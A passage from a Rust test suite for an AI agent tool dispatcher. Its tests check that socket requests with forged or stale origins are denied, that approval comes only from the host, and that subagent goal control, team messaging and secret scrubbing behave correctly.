    (dispatcher, server)
}

#[cfg(unix)]
async fn code_client_managed_command(
    dispatcher: &AgentToolDispatcher,
    owner: Uuid,
    command: &str,
) -> (String, crate::native_process::ProcessSnapshot) {
    let environment = dispatcher.environment_for_command();
    let parent = environment["BORG_TOOL_CALL_ID"].clone();
    let result = dispatcher
        .execution_provider()
        .command(crate::ExecutionCommandRequest {
            process_id: None,
            owner_session_id: owner,
            root: dispatcher.runtime_root.clone(),
            command: command.to_string(),
            workdir: None,
            yield_time_ms: Some(0),
            max_output_tokens: Some(1024),
            timeout_ms: 10_000,
            journal: None,
            environment,
            cancellation: None,
        })
        .await
        .unwrap();
    (parent, result)
}

#[cfg(unix)]
async fn code_client_socket_request(server: &AgentToolServer, parent: &str) -> Value {
    code_client_wire_request(server, json!({"name": "read_file", "arguments": {"path": "socket-evidence.txt", "action": "read"}, "parent": parent, "workflow_approved": true})).await
}

#[cfg(unix)]
async fn code_client_wire_request(server: &AgentToolServer, request: Value) -> Value {
    let mut socket = tokio::net::UnixStream::connect(&server.socket_path)
        .await
        .unwrap();
    socket
        .write_all(format!("{request}\n").as_bytes())
        .await
        .unwrap();
    let mut line = String::new();
    tokio::time::timeout(
        Duration::from_secs(5),
        BufReader::new(socket).read_line(&mut line),
    )
    .await
    .unwrap()
    .unwrap();
    serde_json::from_str(&line).unwrap()
}

#[tokio::test]
#[cfg(unix)]
async fn command_sdk_socket_rejects_forged_cross_session_and_stale_origins() {
    let root = tempdir().unwrap();
    std::fs::write(
        root.path().join("socket-evidence.txt"),
        "private socket fixture",
    )
    .unwrap();
    let owner = Uuid::new_v4();
    let (dispatcher, server) =
        code_client_socket_fixture(root.path(), owner, PermissionMode::FullAccess).await;
    let provider = dispatcher.execution_provider();
    let (parent, live) = code_client_managed_command(&dispatcher, owner, "read gate").await;
    assert!(live.running);
    assert!(
        provider
            .command_context(owner, &parent)
            .await
            .unwrap()
            .is_some()
    );
    assert!(
        code_client_socket_request(&server, &parent)
            .await
            .get("error")
            .is_none(),
        "a live same-session command must remain callable"
    );
    let foreign_owner = Uuid::new_v4();
    let (foreign_parent, foreign) =
        code_client_managed_command(&dispatcher, foreign_owner, "read gate").await;
    assert!(foreign.running);
    for invalid in [Uuid::new_v4().to_string(), foreign_parent] {
        let denied = code_client_socket_request(&server, &invalid).await;
        assert!(
            denied["error"]
                .as_str()
                .is_some_and(|error| error.contains("originating command")),
            "{denied}"
        );
        assert!(denied.get("result").is_none());
    }
    provider
        .write_stdin(crate::ExecutionStdinRequest {
            owner_session_id: owner,
            process_id: live.session_id,
            chars: None,
            terminate: true,
            yield_time_ms: Some(1000),
            max_output_tokens: None,
        })
        .await
        .unwrap();
    assert!(
        provider
            .command_context(owner, &parent)
            .await
            .unwrap()
            .is_none()
    );
    let stale = code_client_socket_request(&server, &parent).await;
    assert!(
        stale["error"]
            .as_str()
            .is_some_and(|error| error.contains("originating command")),
        "{stale}"
    );
    provider.terminate_session(foreign_owner).await.unwrap();
    dispatcher.persistent_runtimes.stop_session(owner).await;
}

// A real live origin proves identity, not approval. Neither a mutable SDK
// environment nor a wire boolean may upgrade its host-issued authority.
#[tokio::test]
#[cfg(unix)]
async fn command_sdk_socket_approval_comes_only_from_host_command_context() {
    let python = std::env::var("BORG_PYTHON_RUNTIME").unwrap_or_else(|_| "python3".to_string());
    if !tokio::process::Command::new(python)
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    let root = tempdir().unwrap();
    let owner = Uuid::new_v4();
    let (dispatcher, server) =
        code_client_socket_fixture(root.path(), owner, PermissionMode::Manual).await;
    let provider = dispatcher.execution_provider();
    let (unapproved_parent, unapproved) =
        code_client_managed_command(&dispatcher, owner, "read gate").await;
    assert!(
        !provider
            .command_context(owner, &unapproved_parent)
            .await
            .unwrap()
            .unwrap()
            .approved
    );
    for parent in [None, Some(unapproved_parent.as_str())] {
        let denied = code_client_wire_request(
            &server,
            json!({
                "name": "runtime_exec", "arguments": {"code": "42"}, "parent": parent,
                "workflow_approved": true,
            }),
        )
        .await;
        assert!(
            denied["error"]
                .as_str()
                .is_some_and(|error| error.contains("Full Access")),
            "{denied}"
        );
        assert!(denied.get("result").is_none());
    }
    assert!(
        provider
            .command_context(owner, &unapproved_parent)
            .await
            .unwrap()
            .is_some()
    );
    let mut environment = dispatcher.environment_for_command();
    environment.insert("BORG_AGENT_TOOL_APPROVED".to_string(), "1".to_string());
    let approved_parent = environment["BORG_TOOL_CALL_ID"].clone();
    let approved = provider
        .command(crate::ExecutionCommandRequest {
            process_id: None,
            owner_session_id: owner,
            root: root.path().to_path_buf(),
            command: "read gate".to_string(),
            workdir: None,
            yield_time_ms: Some(0),
            max_output_tokens: None,
            timeout_ms: 10_000,
            journal: None,
            environment,
            cancellation: None,
        })
        .await
        .unwrap();
    assert!(
        provider
            .command_context(owner, &approved_parent)
            .await
            .unwrap()
            .unwrap()
            .approved
    );
    let accepted = code_client_wire_request(
        &server,
        json!({
            "name": "runtime_exec", "arguments": {"code": "42"}, "parent": approved_parent,
            "workflow_approved": false,
        }),
    )
    .await;
    assert_eq!(
        accepted["result"]["value"], 42,
        "host-attested approval must not depend on a client flag: {accepted}"
    );
    for command in [unapproved, approved] {
        provider
            .write_stdin(crate::ExecutionStdinRequest {
                owner_session_id: owner,
                process_id: command.session_id,
                chars: None,
                terminate: true,
                yield_time_ms: Some(1000),
                max_output_tokens: None,
            })
            .await
            .unwrap();
    }
    dispatcher.persistent_runtimes.stop_session(owner).await;
}

#[tokio::test]
#[cfg(unix)]
async fn installed_python_sdk_refuses_runtime_reentry_and_preserves_native_routing() {
    if !tokio::process::Command::new("python3")
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    let root = tempdir().unwrap();
    let owner = Uuid::new_v4();
    let (dispatcher, _server) =
        code_client_socket_fixture(root.path(), owner, PermissionMode::FullAccess).await;
    let skill = root.path().join(".agents/skills/sdk-origin-probe");
    std::fs::create_dir_all(&skill).unwrap();
    std::fs::write(skill.join("SKILL.md"), "---\nname: sdk-origin-probe\ndescription: Socket SDK fixture\n---\nSDK routing evidence.\n").unwrap();
    std::fs::write(root.path().join("sdk_reentry.py"), r#"import borg
names = {tool['name'] for tool in borg.tools()}
assert {'runtime_exec', 'read_skill', 'exec_command', 'write_stdin', 'context', 'run_blu_workflow'} <= names, names
assert 'SDK routing evidence.' in borg.read_skill(name='sdk-origin-probe', action='read')['content']
result = borg.exec_command(cmd='printf routed', yield_time_ms=5000, timeout_ms=5000, action='route')
assert result['exit_code'] == 0 and result['stdout'] == 'routed', result
try:
    borg.runtime_exec(code='marker = 0')
    raise AssertionError('recursive execution was accepted')
except borg.BorgError as error:
    assert 'cannot re-enter its active worker' in str(error), str(error)
print('refused', flush=True)
"#).unwrap();
    let result = tokio::time::timeout(Duration::from_secs(12), dispatcher.call("runtime_exec", json!({"code": r#"marker = 42
names = {tool['name'] for tool in borg.tools()}
assert {'runtime_exec', 'read_skill', 'exec_command', 'write_stdin', 'context'} <= names, names
assert 'SDK routing evidence.' in borg.call('read_skill', {'name': 'sdk-origin-probe', 'action': 'read'})['content']
command = borg.exec('python3 sdk_reentry.py', yield_time_ms=5000, timeout_ms=8000, action='sdk test')
assert not command['running'] and command['exit_code'] == 0, command
assert command['stdout'].strip() == 'refused', command
marker"#}))).await.expect("SDK reentry must refuse without waiting on its caller").unwrap();
    assert_eq!(result["value"], 42);
    assert_eq!(
        dispatcher
            .call("runtime_exec", json!({"code": "marker"}))
            .await
            .unwrap()["value"],
        42
    );
    if tokio::process::Command::new("bun")
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        let cross = tokio::time::timeout(
            Duration::from_secs(8),
            dispatcher.call(
                "runtime_exec",
                json!({"code": "borg.runtime_exec(runtime='javascript', code='41 + 1')['value']"}),
            ),
        )
        .await
        .unwrap()
        .unwrap();
        assert_eq!(
            cross["value"], 42,
            "noncyclic cross-runtime calls must not have a blanket denial"
        );
    }
    dispatcher.persistent_runtimes.stop_session(owner).await;
    dispatcher
        .execution_provider()
        .terminate_session(owner)
        .await
        .unwrap();
}

#[tokio::test]
#[cfg(unix)]
async fn installed_sdk_disconnect_cancels_only_its_queued_runtime_request() {
    if !tokio::process::Command::new("python3")
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    struct HoldingHost {
        entered: tokio::sync::Notify,
        release: tokio::sync::Notify,
    }
    #[async_trait::async_trait]
    impl RuntimeHost for HoldingHost {
        async fn call(&self, _: &str, _: Value) -> Result<Value> {
            self.entered.notify_one();
            self.release.notified().await;
            Ok(json!(42))
        }
    }
    let root = tempdir().unwrap();
    let owner = Uuid::new_v4();
    let (dispatcher, _server) =
        code_client_socket_fixture(root.path(), owner, PermissionMode::FullAccess).await;
    let (events, mut notices) = tokio::sync::mpsc::channel(8);
    dispatcher.set_turn_events(&events);
    let worker = dispatcher
        .persistent_runtimes
        .python_for_session(owner, root.path(), None)
        .await;
    let holding = Arc::new(HoldingHost {
        entered: tokio::sync::Notify::new(),
        release: tokio::sync::Notify::new(),
    });
    let runtime = worker.clone();
    let host = holding.clone();
    let active = tokio::spawn(async move {
        runtime
            .execute("marker = 42\nborg.call('hold', {})", None, host)
            .await
    });
    tokio::time::timeout(Duration::from_secs(5), holding.entered.notified())
        .await
        .unwrap();
    std::fs::write(
        root.path().join("sdk_queue.py"),
        r#"import borg, socket, threading
sockets, failures = [], []
class SDKSocket(socket.socket):
    def connect(self, address):
        super().connect(address)
        sockets.append(self)
borg.socket.socket = SDKSocket
def request():
    try:
        borg.runtime_exec(code='marker = 0')
    except borg.BorgError as error:
        failures.append(str(error))
thread = threading.Thread(target=request)
thread.start()
input()
sockets[0].shutdown(socket.SHUT_RDWR)
thread.join(2)
assert not thread.is_alive() and failures, failures
print('disconnected', flush=True)
input()
"#,
    )
    .unwrap();
    let (parent, command) =
        code_client_managed_command(&dispatcher, owner, "python3 sdk_queue.py").await;
    assert!(command.running);
    let started = tokio::time::timeout(Duration::from_secs(5), notices.recv())
        .await
        .unwrap()
        .unwrap();
    let call_id = match started {
        SessionEventKind::ToolStarted {
            tool_call_id,
            name,
            parent_tool_call_id,
            ..
        } => {
            assert_eq!(name, "runtime_exec");
            assert_eq!(parent_tool_call_id.as_deref(), Some(parent.as_str()));
            tool_call_id
        }
        other => panic!("expected queued SDK runtime request, got {other:?}"),
    };
    let provider = dispatcher.execution_provider();
    provider
        .write_stdin(crate::ExecutionStdinRequest {
            owner_session_id: owner,
            process_id: command.session_id,
            chars: Some("disconnect\n".into()),
            terminate: false,
            yield_time_ms: Some(0),
            max_output_tokens: None,
        })
        .await
        .unwrap();
    let completion = tokio::time::timeout(Duration::from_secs(5), notices.recv())
        .await
        .unwrap()
        .unwrap();
    match completion {
        SessionEventKind::ToolCompleted {
            tool_call_id,
            is_error,
            output,
            ..
        } => {
            assert_eq!(tool_call_id, call_id);
            assert!(is_error && output.contains("cancel"), "{output}");
        }
        other => panic!("expected cancelled SDK request, got {other:?}"),
    }
    assert!(
        !active.is_finished(),
        "disconnect must not cancel the independent active worker"
    );
    assert!(
        provider
            .command_context(owner, &parent)
            .await
            .unwrap()
            .is_some(),
        "request cancellation must not kill its originating command"
    );
    holding.release.notify_one();
    assert_eq!(
        tokio::time::timeout(Duration::from_secs(5), active)
            .await
            .unwrap()
            .unwrap()
            .unwrap()
            .value,
        42
    );
    assert_eq!(
        dispatcher
            .call("runtime_exec", json!({"code": "marker"}))
            .await
            .unwrap()["value"],
        42,
        "cancelled queued code must never execute later"
    );
    provider
        .write_stdin(crate::ExecutionStdinRequest {
            owner_session_id: owner,
            process_id: command.session_id,
            chars: None,
            terminate: true,
            yield_time_ms: Some(1000),
            max_output_tokens: None,
        })
        .await
        .unwrap();
    dispatcher.persistent_runtimes.stop_session(owner).await;
}

#[tokio::test]
async fn parent_goal_control_routes_real_actions_and_denies_unrelated_callers() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        2,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let (child, mut rx) = {
        let mut table = coordinator.table.lock().await;
        let child = table.reserve("worker", &launch()).unwrap().session_id;
        let (tx, rx) = mpsc::channel(8);
        let entry = table.entries.get_mut(&child).unwrap();
        entry.snapshot.status = SubagentStatus::Running;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
        entry.commands = Some(tx);
        (child, rx)
    };
    bind_test_team(directory.path(), &store, root, &[child]).await;
    let goal = crate::SessionGoal::new("original".into(), None);
    store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::GoalUpdated { goal: goal.clone() },
        ))
        .await
        .unwrap();
    let before = coordinator
        .call_tool_as(root, "get_agent_goal", json!({"target":"worker"}))
        .await
        .unwrap();
    assert_eq!(before["goal"]["id"], json!(goal.id));
    for action in [
        json!({"type":"set","objective":"revised"}),
        json!({"type":"pause"}),
        json!({"type":"resume"}),
        json!({"type":"clear"}),
        json!("pause"),
    ] {
        let request = json!({"target":"worker","goal_action":action});
        assert!(
            coordinator
                .call_tool_as(Uuid::new_v4(), "control_agent_goal", request.clone())
                .await
                .is_err()
        );
        let result = coordinator
            .call_tool_as(root, "control_agent_goal", request)
            .await
            .unwrap();
        assert_eq!(result["accepted"], true);
        assert!(result["applied"].is_null());
        match rx.recv().await.unwrap() {
            HostCommand::AgentGoal {
                session_id,
                action: received,
            } => {
                assert_eq!(session_id, child);
                assert_eq!(
                    serde_json::to_value(received).unwrap()["type"],
                    *action.get("type").unwrap_or(&action)
                );
            }
            other => panic!("wrong command: {other:?}"),
        }
    }
    coordinator
        .call_tool_as(root, "interrupt_agent", json!({"target":"worker"}))
        .await
        .unwrap();
    assert!(matches!(
        rx.recv().await,
        Some(HostCommand::Interrupt { .. })
    ));
    let resume = json!({"target":"worker","goal_action":{"type":"resume"}});
    let mut limited = goal.clone();
    limited.status = crate::GoalStatus::BudgetLimited;
    store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::GoalUpdated { goal: limited },
        ))
        .await
        .unwrap();
    assert!(
        coordinator
            .call_tool_as(root, "control_agent_goal", resume.clone())
            .await
            .is_err()
    );
    assert!(
        rx.try_recv().is_err(),
        "a rejected goal resume must not lift the interrupt"
    );
    store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::GoalUpdated { goal: goal.clone() },
        ))
        .await
        .unwrap();
    coordinator
        .call_tool_as(root, "control_agent_goal", resume.clone())
        .await
        .unwrap();
    assert!(
        matches!(rx.recv().await, Some(HostCommand::AgentGoal { session_id, action: crate::GoalAction::Resume }) if session_id == child)
    );
    coordinator
        .call_tool_as(root, "interrupt_agent", json!({"target":"worker"}))
        .await
        .unwrap();
    assert!(matches!(
        rx.recv().await,
        Some(HostCommand::Interrupt { .. })
    ));
    assert_eq!(store.state(child).await.unwrap().goal.unwrap().id, goal.id);
    scratch.discard().await;
}

#[test]
fn scout_settings_select_available_routes_without_unapproved_api_billing() {
    let settings = ScoutSettings::default();
    let routes = settings.routes().unwrap();
    let mut capabilities = test_provider_capabilities();
    for capability in &mut capabilities {
        capability.billing = Some(crate::BillingLane::Subscription);
    }
    let primary = select_scout_route(&routes, &capabilities).unwrap();
    assert_eq!(primary.model.as_deref(), Some("claude-haiku-5-5"));
    assert_eq!(primary.effort.as_deref(), Some("xhigh"));
    capabilities
        .iter_mut()
        .find(|c| c.provider == CodingProvider::Claude)
        .unwrap()
        .can_spawn = false;
    let fallback = select_scout_route(&routes, &capabilities).unwrap();
    assert_eq!(fallback.model.as_deref(), Some("gpt-6-luna"));
    assert_eq!(fallback.effort.as_deref(), Some("xhigh"));
    capabilities
        .iter_mut()
        .find(|c| c.provider == CodingProvider::Codex)
        .unwrap()
        .billing = Some(crate::BillingLane::ApiKey);
    assert!(select_scout_route(&routes, &capabilities).is_none());
    let configured: ScoutSettings = toml::from_str(
        r#"
model = "gpt-6-luna@high"
fallback = []
allow_api_billing = true
"#,
    )
    .unwrap();
    let configured_routes = configured.routes().unwrap();
    assert_eq!(
        select_scout_route(&configured_routes, &capabilities)
            .unwrap()
            .effort
            .as_deref(),
        Some("high")
    );
    assert!(toml::from_str::<ScoutSettings>("unknown = true").is_err());
    assert!(
        ScoutSettings {
            model: "claude-haiku-5-5@invalid".into(),
            ..settings
        }
        .routes()
        .is_err()
    );
}

#[test]
fn scout_child_transcripts_are_not_parent_model_context() {
    let event = SessionEventKind::SubagentActivity {
        activity: SubagentActivityKind::Updated,
        agent: {
            let mut table = SubagentTable {
                root_session_id: Uuid::new_v4(),
                max_children: 2,
                entries: HashMap::new(),
                task_names: HashMap::new(),
                parking: None,
                resume_after_restore: Vec::new(),
            };
            table.reserve("scout", &launch()).unwrap()
        },
        event: Some(Box::new(SessionEvent::new(
            Uuid::new_v4(),
            1,
            SessionEventKind::ToolCompleted {
                tool_call_id: "scout-search".into(),
                output: "large private exploration result".into(),
                output_ref: None,
                parent_tool_call_id: None,
                input: None,
                input_ref: None,
                is_error: false,
            },
        ))),
    };
    assert!(!event.is_context_relevant());
    assert!(event.is_subagent_relevant());
}

// A full child channel used to park the director indefinitely while holding
// the roster lock. Timeout must preserve the message and release that lock.
#[tokio::test]
async fn saturated_child_message_send_is_bounded_and_preserves_the_message() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        1,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let (child, _rx) = {
        let mut table = coordinator.table.lock().await;
        let child = table.reserve("worker", &launch()).unwrap().session_id;
        let (tx, rx) = mpsc::channel(1);
        tx.try_send(HostCommand::Stop { session_id: child })
            .unwrap();
        let entry = table.entries.get_mut(&child).unwrap();
        entry.snapshot.status = SubagentStatus::Running;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
        entry.commands = Some(tx);
        (child, rx)
    };
    bind_test_team(directory.path(), &store, root, &[child]).await;
    let error = tokio::time::timeout(
        Duration::from_secs(3),
        coordinator.call_tool_as(
            root,
            "send_message",
            json!({"target":"worker", "message":"keep this once"}),
        ),
    )
    .await
    .expect("full channel cannot park the director indefinitely")
    .unwrap_err();
    assert!(error.to_string().contains("do not resend"));
    let message_id = tokio::time::timeout(Duration::from_secs(1), async {
        let table = coordinator.table.lock().await;
        let inbox = &table.entries.get(&child).unwrap().inbox;
        assert_eq!(inbox.len(), 1);
        assert_eq!(inbox[0].report_text, "keep this once");
        inbox[0].message_id
    })
    .await
    .expect("timed-out send releases the roster lock");
    let status = coordinator
        .call_tool_as(root, "get_message_status", json!({"message_id":message_id}))
        .await
        .unwrap();
    assert_eq!(status["deliveries"].as_array().unwrap().len(), 1);
    scratch.discard().await;
}

// Admission and acknowledgement are not answers. Only an explicitly linked
// response from a recorded recipient, delivered to the caller, is reply evidence.
#[tokio::test]
async fn message_status_distinguishes_notifications_acknowledgements_and_linked_replies() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        2,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let (child, observer, mut input) = {
        let mut table = coordinator.table.lock().await;
        let child = table.reserve("worker", &launch()).unwrap().session_id;
        let observer = table.reserve("observer", &launch()).unwrap().session_id;
        let (tx, rx) = mpsc::channel(8);
        let entry = table.entries.get_mut(&child).unwrap();
        entry.snapshot.status = SubagentStatus::Running;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
        entry.commands = Some(tx);
        (child, observer, rx)
    };
    bind_test_team(directory.path(), &store, root, &[child, observer]).await;
    let request = coordinator
        .call_tool_as(
            root,
            "followup_task",
            json!({"target":"worker", "message":"send specific evidence"}),
        )
        .await
        .unwrap();
    assert_eq!(request["action_requested"], true);
    let request_id: Uuid = serde_json::from_value(request["message_id"].clone()).unwrap();
    let HostCommand::TeamPrompt { text, .. } = input.recv().await.unwrap() else {
        panic!("team prompt")
    };
    assert!(text.contains(&format!("Message ID: {request_id}")));
    coordinator
        .call_tool_as(
            child,
            "acknowledge_team_message",
            json!({"message_id":request_id}),
        )
        .await
        .unwrap();
    let acknowledged = coordinator
        .call_tool_as(root, "get_message_status", json!({"message_id":request_id}))
        .await
        .unwrap();
    assert_eq!(acknowledged["deliveries"][0]["state"], "acknowledged");
    assert!(
        acknowledged["reply_evidence"]["linked_replies"]
            .as_array()
            .unwrap()
            .is_empty()
    );
    for (sender, linked, text) in [
        (child, false, "unrelated status"),
        (observer, true, "not a requested recipient"),
        (child, true, "here is the requested evidence"),
    ] {
        let mut args = json!({"target":"/root", "message":text, "wake":false});
        if linked {
            args["reply_to_message_id"] = json!(request_id);
        }
        let receipt = coordinator
            .call_tool_as(sender, "send_message", args)
            .await
            .unwrap();
        assert_eq!(receipt["action_requested"], false);
    }
    let status = coordinator
        .call_tool_as(root, "get_message_status", json!({"message_id":request_id}))
        .await
        .unwrap();
    let replies = status["reply_evidence"]["linked_replies"]
        .as_array()
        .unwrap();
    assert_eq!(replies.len(), 1);
    assert_eq!(replies[0]["author_id"], child.to_string());
    assert_eq!(replies[0]["preview"], "here is the requested evidence");
    assert!(status["deliveries"][0]["evidence"]["acted_on"].is_null());
    let private = coordinator
        .call_tool_as(
            observer,
            "get_message_status",
            json!({"message_id":request_id}),
        )
        .await
        .unwrap();
    assert!(
        private["reply_evidence"]["linked_replies"]
            .as_array()
            .unwrap()
            .is_empty()
    );
    scratch.discard().await;
}

#[test]
fn message_tool_requires_explicit_notification_or_wake_choice() {
    let tools = subagent_tool_specs(CodingProvider::Codex);
    let notify = tools
        .iter()
        .find(|tool| tool["name"] == "send_message")
        .unwrap();
    assert!(
        notify["inputSchema"]["required"]
            .as_array()
            .unwrap()
            .contains(&json!("wake"))
    );
    let request = tools
        .iter()
        .find(|tool| tool["name"] == "followup_task")
        .unwrap();
    assert!(
        !request["inputSchema"]["required"]
            .as_array()
            .unwrap()
            .contains(&json!("wake"))
    );
}

#[tokio::test]
async fn a_parent_controls_its_childs_goal() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (_scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let (child, grandchild, mut rx) = {
        let mut table = coordinator.table.lock().await;
        let child = table.reserve("worker", &launch()).unwrap().session_id;
        let grandchild = table
            .reserve_as(child, "nested", &launch())
            .unwrap()
            .session_id;
        let (tx, rx) = mpsc::channel(8);
        let entry = table.entries.get_mut(&grandchild).unwrap();
        entry.snapshot.status = SubagentStatus::Running;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
        entry.commands = Some(tx);
        (child, grandchild, rx)
    };
    bind_test_team(directory.path(), &store, root, &[child]).await;
    store
        .register_child_session(child, grandchild)
        .await
        .unwrap();
    store
        .append(SessionEvent::new(
            grandchild,
            0,
            SessionEventKind::GoalUpdated {
                goal: crate::SessionGoal::new("original".into(), None),
            },
        ))
        .await
        .unwrap();
    let set = json!({"target": grandchild, "goal_action": {"type": "set", "objective": "revised"}});
    let accepted = coordinator
        .call_tool_as(child, "control_agent_goal", set)
        .await
        .unwrap();
    assert_eq!(accepted["accepted"], true);
    assert!(matches!(
        rx.recv().await,
        Some(HostCommand::AgentGoal { session_id, .. }) if session_id == grandchild
    ));
    let resume = json!({"target": grandchild, "goal_action": {"type": "resume"}});
    coordinator
        .call_tool_as(child, "control_agent_goal", resume)
        .await
        .unwrap();
    assert!(matches!(
        rx.recv().await,
        Some(HostCommand::AgentGoal {
            action: crate::GoalAction::Resume,
            ..
        })
    ));
}

#[tokio::test]
async fn team_batch_goal_handoff_is_ordered_authorized_and_not_replayed() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let (child, grandchild, mut rx) = {
        let mut table = coordinator.table.lock().await;
        let child = table.reserve("worker", &launch()).unwrap().session_id;
        let grandchild = table
            .reserve_as(child, "nested", &launch())
            .unwrap()
            .session_id;
        let (tx, rx) = mpsc::channel(8);
        let entry = table.entries.get_mut(&child).unwrap();
        entry.snapshot.status = SubagentStatus::Running;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
        entry.commands = Some(tx);
        (child, grandchild, rx)
    };
    bind_test_team(directory.path(), &store, root, &[child]).await;
    store
        .register_child_session(child, grandchild)
        .await
        .unwrap();
    let mut goal = crate::SessionGoal::new("original".into(), None);
    goal.status = crate::GoalStatus::Blocked;
    goal.tokens_used = 42;
    store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::GoalUpdated { goal: goal.clone() },
        ))
        .await
        .unwrap();
    let denied = coordinator.call_tool_as(grandchild, "team_batch", json!({"idempotency_key": "unauthorized", "operations": [
        {"session_id": child, "operation": "control_agent_goal", "goal_action": {"type": "resume"}}]
    })).await.unwrap_err();
    assert!(denied.to_string().contains("not an owned descendant"));
    assert!(coordinator.call_tool_as(root, "team_batch", json!({"idempotency_key": "invalid", "operations": [
        {"session_id": child, "operation": "followup_task", "message": "must not be sent"},
        {"session_id": child, "operation": "control_agent_goal", "goal_action": {"type": "set", "objective": " "}}]
    })).await.is_err());
    assert!(
        rx.try_recv().is_err(),
        "invalid batch must fail before sending earlier operations"
    );
    let request = json!({"idempotency_key": "goal-handoff", "operations": [
        {"session_id": child, "operation": "control_agent_goal", "goal_action": {"type": "resume"}},
        {"session_id": child, "operation": "followup_task", "message": "continue assigned work"}]
    });
    let receipt = coordinator
        .call_tool_as(root, "team_batch", request.clone())
        .await
        .unwrap();
    let queued = &receipt["receipt"]["results"][0];
    assert_eq!(queued["accepted"], true);
    assert!(queued["applied"].is_null());
    assert!(matches!(
        rx.recv().await.unwrap(),
        HostCommand::AgentGoal {
            action: crate::GoalAction::Resume,
            ..
        }
    ));
    assert!(matches!(
        rx.recv().await.unwrap(),
        HostCommand::TeamPrompt { .. }
    ));
    let recorded = store.state(child).await.unwrap().goal.unwrap();
    assert_eq!(
        recorded, goal,
        "enqueueing must not mutate canonical goal identity/accounting or claim application"
    );
    goal.status = crate::GoalStatus::Complete;
    store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::GoalUpdated { goal },
        ))
        .await
        .unwrap();
    let replay = coordinator
        .call_tool_as(root, "team_batch", request)
        .await
        .unwrap();
    assert_eq!(replay["operation_id"], receipt["operation_id"]);
    assert!(
        rx.try_recv().is_err(),
        "submitted goal and wake must not replay after state changes"
    );
    let failed_handoff = json!({"idempotency_key": "rejected-handoff", "operations": [
        {"session_id": child, "operation": "control_agent_goal", "goal_action": {"type": "resume"}},
        {"session_id": child, "operation": "followup_task", "message": "must remain unsent"}]
    });
    for _ in 0..2 {
        let failed = coordinator
            .call_tool_as(root, "team_batch", failed_handoff.clone())
            .await
            .unwrap();
        assert_eq!(
            failed["receipt"]["results"][0]["state"],
            "failed_or_uncertain"
        );
        assert_eq!(failed["receipt"]["results"][1]["state"], "pending");
        assert!(
            rx.try_recv().is_err(),
            "rejected resume must not admit a later wake, including on replay"
        );
    }
    scratch.discard().await;
}

// A bounded wait must not make a workspace-only report unretrievable after
// acknowledgement, or let another workspace member read a private body.
#[tokio::test]
async fn acknowledged_team_message_body_is_paged_private_and_read_only() {
    let (directory, scratch, coordinator, root, worker) = waiting_team().await;
    let observer = coordinator
        .table
        .lock()
        .await
        .reserve("observer", &launch())
        .unwrap()
        .session_id;
    coordinator
        .store
        .register_child_session(root, observer)
        .await
        .unwrap();
    let workspace = coordinator.workspace_store().await.unwrap();
    let human = crate::local_human_participant_id("Human");
    workspace
        .ensure_execution_workspace(root, "test team", human, "Human", observer, "Observer")
        .await
        .unwrap();
    let text = format!(
        "{}\nkey: sk-proj-{}\n done \n",
        "é🔭\n".repeat(1500),
        "A".repeat(32)
    );
    // The send path trims input before persisting its canonical message.
    let expected = crate::secret_scrub::scrub_secrets(text.trim()).into_owned();
    assert_ne!(expected, text);
    let source = directory.path().join("report.png");
    std::fs::write(&source, sample_png()).unwrap();
    let attachments = capture_message_attachments(directory.path(), &[source])
        .await
        .unwrap();
    coordinator
        .send_message_with_options_as(
            worker,
            "/root",
            &text,
            TeamMessageOptions {
                attachments: attachments.clone(),
                ..TeamMessageOptions::default()
            },
        )
        .await
        .unwrap();
    let wait = coordinator
        .wait_for(root, Duration::from_millis(100), WaitSignals::default())
        .await
        .unwrap();
    let id: Uuid = serde_json::from_value(wait["messages"][0]["message_id"].clone()).unwrap();
    assert_eq!(wait["messages"][0]["text_truncated"], true);
    assert!(
        coordinator
            .unread_messages_for_session(root)
            .await
            .unwrap()
            .is_empty()
    );
    assert!(
